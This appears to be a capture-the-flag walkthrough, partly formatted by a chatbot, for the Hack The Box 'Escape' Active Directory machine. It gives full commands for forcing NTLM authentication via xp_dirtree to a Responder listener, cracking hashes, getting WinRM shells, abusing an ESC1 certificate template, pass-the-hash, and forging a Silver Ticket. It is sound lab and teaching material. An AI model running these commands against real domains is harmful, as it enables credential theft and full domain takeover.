
Findings:

- SMB open
    
- MSSQL on 1433
    
- LDAP/Kerberos (AD)
    
- WinRM (5985)
    
- Hostnames: `sequel.htb`, `dc.sequel.htb`
    

Add hosts:

```bash
echo "10.129.228.253 sequel.htb dc.sequel.htb" | sudo tee -a /etc/hosts
```

---

# 🟩 **2. SMB Enumeration**

```bash
smbclient -L //sequel.htb/ -N
smbclient //sequel.htb/public -N
```

Download PDF:

```bash
get "SQL Server Procedures.pdf"
```

Creds found:

```
PublicUser : GuestUserCantWrite1
```

---

# 🟩 **3. MSSQL Access**

```bash
impacket-mssqlclient PublicUser:GuestUserCantWrite1@sequel.htb -windows-auth
```

Force NTLM authentication via xp_dirtree:

On Kali:

```bash
responder -I tun0 -v
```

In SQL:

```sql
EXEC master..xp_dirtree '\\10.10.14.14\test',1,1;
```

Responder captures NTLMv2 hash for **sql_svc**.

Crack:

```bash
john hash --wordlist=/usr/share/wordlists/rockyou.txt
```

Password → `REGGIE1234ronnie`

---

# 🟩 **4. WinRM shell as sql_svc**

```bash
evil-winrm -i sequel.htb -u sql_svc -p REGGIE1234ronnie
```

---

# 🟩 **5. Loot internal files → discover Ryan’s password**

```powershell
ls C:\sqlserver\Logs
type C:\sqlserver\Logs\ERRORLOG.bak
```

Find:

```
Failed login: Ryan.Cooper / NuclearMosquito3
```

---

# 🟩 **6. WinRM shell as Ryan.Cooper**

```bash
evil-winrm -i sequel.htb -u Ryan.Cooper -p NuclearMosquito3
```

Grab user flag:

```powershell
type C:\Users\Ryan.Cooper\Desktop\user.txt
```

---

# 🟩 **7. AD CS Enumeration (PrivEsc)**

Upload Certify:

```bash
upload Certify.exe
```

List CA:

```powershell
.\Certify.exe cas
```

Find vulnerable templates:

```powershell
.\Certify.exe find /vulnerable
```

Vulnerable template:

```
UserAuthentication (ESC1)
```

---

# 🟩 **8. ESC1 Exploit with Certipy**

## **1️⃣ Request Administrator certificate**

```bash
certipy-ad req \
  -u "Ryan.Cooper@sequel.htb" \
  -p "NuclearMosquito3" \
  -target sequel.htb \
  -ca "sequel-dc-ca" \
  -template UserAuthentication \
  -upn "administrator@sequel.htb"
```

Generates:

```
administrator.pfx
```

## **2️⃣ Fix clock skew**

```bash
sudo ntpdate -u dc.sequel.htb
```

## **3️⃣ Authenticate using certificate**

```bash
certipy-ad auth \
  -pfx administrator.pfx \
  -dc-ip 10.129.228.253 \
  -domain sequel.htb \
  -username administrator
```

This prints:

```
Administrator NT Hash: <HASH>
```

---

# 🟩 **9. Pass-the-Hash (WinRM → DA shell)**

```bash
evil-winrm -i 10.129.228.253 -u Administrator -H <NTHASH>
```

---

# 🟩 **10. Root Flag**

```powershell
type C:\Users\Administrator\Desktop\root.txt
```

---

# 🟦 **FINAL ATTACK PATH (Obsidian Summary)**

```
SMB → PDF → MSSQL creds → force NTLM via xp_dirtree → crack sql_svc →
WinRM → find Ryan creds in logs → WinRM as Ryan →
AD CS enumeration → ESC1 → San spoof admin cert →
PKINIT → admin hash → pass-the-hash → SYSTEM
```

---

Here you go bro — **the full _alternate privilege escalation path_ from the Escape write-up**, turned into a clean Obsidian-ready note with every command you need.

This is the **Silver Ticket–style attack** where you forge a Kerberos ticket manually using the cracked `sql_svc` hash.  
This attack path does **NOT** use AD CS at all.

---

# 🟦 **Escape — Alternate PrivEsc Path (Silver Ticket via sql_svc)**

> **Source:** Extracted from the Escape.pdf (pages 11–12)  
> **Goal:** Get Administrator privileges WITHOUT touching AD CS  
> **Technique:** Forge service ticket → authenticate as Administrator to MSSQL → read user/root flags

---

# 🟩 **1. Get domain SID**

Once logged in as `sql_svc`:

```bash
evil-winrm -i sequel.htb -u sql_svc -p REGGIE1234ronnie
```

In the WinRM shell:

```powershell
Get-LocalUser -Name $env:USERNAME | Select sid
```

Example output (from writeup):

```
S-1-5-21-4078382237-1492182817-2568127209-1105
```

Remove the last RID to get **domain SID**:

```
S-1-5-21-4078382237-1492182817-2568127209
```

---

# 🟩 **2. Get NT hash of sql_svc**

We already cracked this earlier:

```
sql_svc : REGGIE1234ronnie
```

Convert password → NT hash (use online tool OR python script):

Example NT hash (from PDF):

```
1443EC19DA4DAC4FFC953BCA1B57B4CF
```

---

# 🟩 **3. Forge Kerberos Ticket with Ticketer**

Because **no SPN is set** on the MSSQL instance, we can use _any string_ for `-spn`.  
The service only validates the signature, not the SPN name.

```bash
impacket-ticketer \
  -nthash 1443EC19DA4DAC4FFC953BCA1B57B4CF \
  -domain-sid S-1-5-21-4078382237-1492182817-2568127209 \
  -domain sequel.htb \
  -dc-ip dc.sequel.htb \
  -spn nonexistent/DC.SEQUEL.HTB \
  Administrator
```

This outputs:

```
Administrator.ccache
```

---

# 🟩 **4. Export your forged ticket**

```bash
export KRB5CCNAME=Administrator.ccache
```

---

# 🟩 **5. Authenticate to MSSQL using Kerberos (no password, no real ticket)**

```bash
impacket-mssqlclient -k dc.sequel.htb
```

You're now **Administrator** to the SQL Server.

---

# 🟩 **6. Read the flags using the SQL engine**

### **User flag:**

```sql
SELECT * FROM OPENROWSET(BULK N'C:\Users\Ryan.Cooper\Desktop\user.txt', SINGLE_CLOB) AS Contents;
```

### **Root flag:**

```sql
SELECT * FROM OPENROWSET(BULK N'C:\Users\Administrator\Desktop\root.txt', SINGLE_CLOB) AS Contents;
```

Done — **rooted without ever touching AD CS**.

---

# 🟦 **FULL ALTERNATE PRIVESC SUMMARY (Obsidian TL;DR)**

```
1. Crack sql_svc NTLM → get cleartext password
2. Login as sql_svc via WinRM
3. Extract SID → derive domain SID
4. Convert sql_svc password → NT hash
5. Forge Administrator TGS using ticketer (Silver Ticket)
6. Set KRB5CCNAME to forged ticket
7. Connect to MSSQL via Kerberos (-k)
8. Use OPENROWSET to read user.txt + root.txt
```

---

# 🟧 **Differences vs Main Path**

|Path|Method|Requires AD CS?|Final Primitive|
|---|---|---|---|
|**Main**|ESC1 → Cert request → PKINIT → Admin hash|✔️ Yes|DA shell via WinRM|
|**Alternate**|Silver Ticket using sql_svc’s NT hash|❌ No|DA-level access inside MSSQL|

---
